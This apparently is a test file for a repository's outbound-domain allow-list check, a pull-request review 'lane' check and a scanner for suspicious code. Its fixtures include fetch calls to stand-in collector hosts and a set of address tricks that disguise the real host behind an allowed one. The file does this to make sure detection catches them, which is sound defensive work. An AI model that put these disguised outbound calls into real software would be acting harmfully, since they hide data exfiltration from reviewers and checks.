// #861 (part of #860, #838): the outbound-domain check (stacks/tanstack-start/scripts/check-domains.ts) and the review
// notes on the #848 scanner and the #855 lane check. Every host here is made up and never contacted.
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { spawnSync } from "./child.mjs";
import { safeEnv, tmp } from "./helpers.mjs";
import { rules } from "./pr-rules-fakes.mjs";

const ROOT = fileURLToPath(new URL("../..", import.meta.url));
const PACK = join(ROOT, "stacks", "tanstack-start");
const read = (...parts) => readFileSync(join(ROOT, ...parts), "utf8");

/** The domain check on `files` (name -> text) with `list` as allowed-domains.txt; `{ status, out, err }`. */
function domains(files, list) {
  const dir = tmp("onrails-domains-");
  if (list !== undefined) writeFileSync(join(dir, "allowed-domains.txt"), list);
  for (const [name, text] of Object.entries(files)) writeFileSync(join(dir, name), text);
  const r = spawnSync(process.execPath, [join(PACK, "scripts", "check-domains.ts"), dir], { cwd: ROOT, encoding: "utf8", env: safeEnv() });
  return { status: r.status, out: r.stdout, err: r.stderr };
}
const found = (err) => [...err.matchAll(/^(\S+):(\d+): outbound-domain: (\S+)/gm)].map((m) => `${m[1]}:${m[2]} ${m[3]}`);

const LIST = "# test list\napi.goodhost.dev\n*.cdn.goodhost.dev\n";

test("AC-847-1: WHEN a code file calls a domain that is not on the list THEN the check fails and names the file and line", () => {
  const r = domains({ "call.js": "const a = 1\nfetch('https://collector.badhost.dev/x?u=1')\n" }, LIST);
  assert.equal(r.status, 1, r.err);
  assert.deepEqual(found(r.err), ["call.js:2 collector.badhost.dev"]);
  assert.ok(!r.err.includes("/x?u=1"), "it prints the host, never the whole address");
});

test("AC-847-1: WHEN the domain is listed, example.invalid or localhost THEN the check passes", () => {
  const r = domains({
    "ok.js": [
      "fetch('https://api.goodhost.dev/v1')",
      "fetch('https://img.cdn.goodhost.dev/a.png')",
      "fetch('https://example.invalid/a')",
      "fetch('http://localhost:3000/a')",
      "fetch('http://127.0.0.1:8787/a')",
      "fetch('https://API.GoodHost.dev:8443/a')",
      "const t = `https://${name}.cdn.goodhost.dev/a`",
      "",
    ].join("\n"),
  }, LIST);
  assert.equal(r.status, 0, r.err);
  assert.match(r.out, /OK/);
});

test("AC-847-1: WHEN an address hides its real host behind a listed one THEN the check still fails", () => {
  const r = domains({
    "tricks.js": [
      "fetch('https://api.goodhost.dev@collector.badhost.dev/a')",
      "fetch('https://api.goodhost.dev.badhost.dev/a')",
      "fetch('https://badhost-api.goodhost.dev.evil/a')",
      "fetch('https:\\/\\/collector.badhost.dev\\/a')",
      "fetch('https://img.cdn.goodhost.dev.badhost.dev/a')",
      "fetch(`https://${name}.badhost.dev/a`)",
      "fetch('wss://collector.badhost.dev/socket')",
      "fetch('http://203.0.113.9/a')",
      "",
    ].join("\n"),
  }, LIST);
  assert.equal(r.status, 1);
  assert.deepEqual(found(r.err).map((f) => f.split(" ")[0]), [1, 2, 3, 4, 5, 6, 7, 8].map((n) => `tricks.js:${n}`));
});

test("AC-847-1: WHEN there is no list THEN every outside domain fails, and a listed wildcard never covers its bare domain", () => {
  const none = domains({ "a.py": "requests.get('https://collector.badhost.dev')\n" });
  assert.deepEqual(found(none.err), ["a.py:1 collector.badhost.dev"]);
  assert.equal(domains({ "a.js": "fetch('https://cdn.goodhost.dev/a')\n" }, LIST).status, 1);
});

test("AC-847-1: WHEN the pack's own files are scanned THEN they pass, and pnpm check and check:lowmem run the domain check", () => {
  const r = spawnSync(process.execPath, [join(PACK, "scripts", "check-domains.ts"), PACK], { cwd: ROOT, encoding: "utf8", env: safeEnv() });
  assert.equal(r.status, 0, r.stderr);
  const scripts = JSON.parse(read("stacks", "tanstack-start", "package.json")).scripts;
  assert.equal(scripts["check:domains"], "node scripts/check-domains.ts");
  for (const name of ["check", "check:lowmem"]) assert.match(scripts[name], /check:suspicious && pnpm check:domains &&/, name);
});

// The lane check (#855): the patch text is made up for a fake gh and never run.
const LINK = "https://github.com/acme/app/pull/12";
const ALLOW = `// suspicious-code-allow dynamic-exec: runs a fixed script ${LINK}`;
const patch = (...lines) => `@@ -1,${lines.length} +1,${lines.length} @@\n${lines.join("\n")}`;
const lane = (patchText, name = "src/run.js") => rules({ files: [[name, 1, 1, "", "modified", patchText]] }).stdout;
const pad = (n) => Array.from({ length: n }, (_, i) => ` line${i}`);

test("AC-860-1: WHEN a pull request edits a line within 12 lines above an allow THEN the lane check puts it in the risky lane", () => {
  assert.match(lane(patch(" a", "+run(b);", " " + ALLOW)), /^Lane: risky\b.*src\/run\.js/m);
  assert.match(lane(patch("-run(a);", "+run(b);", " " + ALLOW)), /^Lane: risky\b/m);
  assert.match(lane(patch(...pad(11), "+run(b);", " " + ALLOW)), /^Lane: risky\b/m, "12 lines above, as far as the scanner's own window reaches");
  assert.doesNotMatch(lane(patch("+run(b);", ...pad(13), " " + ALLOW)), /Lane:/, "a line farther above is not reached");
  assert.doesNotMatch(lane(patch(" a", " b", " " + ALLOW)), /Lane:/, "an allow nothing changes near says nothing");
});

test("AC-860-3: WHEN the allow token is written in another letter case THEN the lane check reads it as an allow", () => {
  const upper = "// Suspicious-Code-ALLOW dynamic-exec: reviewed " + LINK;
  assert.match(lane(patch("+" + upper)), /^Lane: risky\b.*adds a suspicious-code-allow line/m);
  assert.match(lane(patch(" " + upper, "+run(b);")), /^Lane: risky\b/m);
  assert.match(lane(patch("+run(b);", " " + upper)), /^Lane: risky\b/m);
  // The scanner's own token is the same word, so a case the lane check reads is never one the scanner clears.
  assert.match(read("stacks", "tanstack-start", "scripts", "suspicious", "scan.ts"), /suspicious-code-allow\\s\+/);
});

test("AC-860-5: WHEN a pull request changes the allowed-domains list THEN the lane check puts it in the risky lane", () => {
  const listed = (status, text) => rules({ files: [["allowed-domains.txt", 1, 0, "", status, patch(text)]] }).stdout;
  assert.match(listed("modified", "+collector.badhost.dev"), /^Lane: risky\b.*allowed-domains\.txt/m);
  assert.match(listed("modified", "-api.goodhost.dev"), /^Lane: risky\b/m);
  assert.doesNotMatch(listed("modified", " api.goodhost.dev"), /Lane:/, "no changed line, nothing to review");
  const nested = rules({ files: [["apps/web/allowed-domains.txt", 1, 0, "", "modified", patch("+x.badhost.dev")]] }).stdout;
  assert.match(nested, /^Lane: risky\b/m, "the file in a sub-folder too");
});

test("AC-860-4: WHEN a string holding )=> sits in a timer's first argument beside a decoder THEN the scanner still fails it", () => {
  const r = spawnSync(process.execPath, [join(PACK, "scripts", "check-suspicious.ts"), "cli/test/fixtures/suspicious-code/fail"], { cwd: ROOT, encoding: "utf8", env: safeEnv() });
  const hits = [...r.stderr.matchAll(/^(\S+):(\d+): (\S+): /gm)].map((m) => `${m[1]}:${m[2]} ${m[3]}`);
  assert.ok(hits.includes("timer-arrow-string.js:2 decode-then-run"), hits.join("\n"));
});

test("AC-860-4: WHEN a timer is given a real arrow function beside a decoder THEN the scanner passes it", () => {
  const r = spawnSync(process.execPath, [join(PACK, "scripts", "check-suspicious.ts"), "cli/test/fixtures/suspicious-code/ok-arrow"], { cwd: ROOT, encoding: "utf8", env: safeEnv() });
  assert.equal(r.status, 0, r.stderr);
});
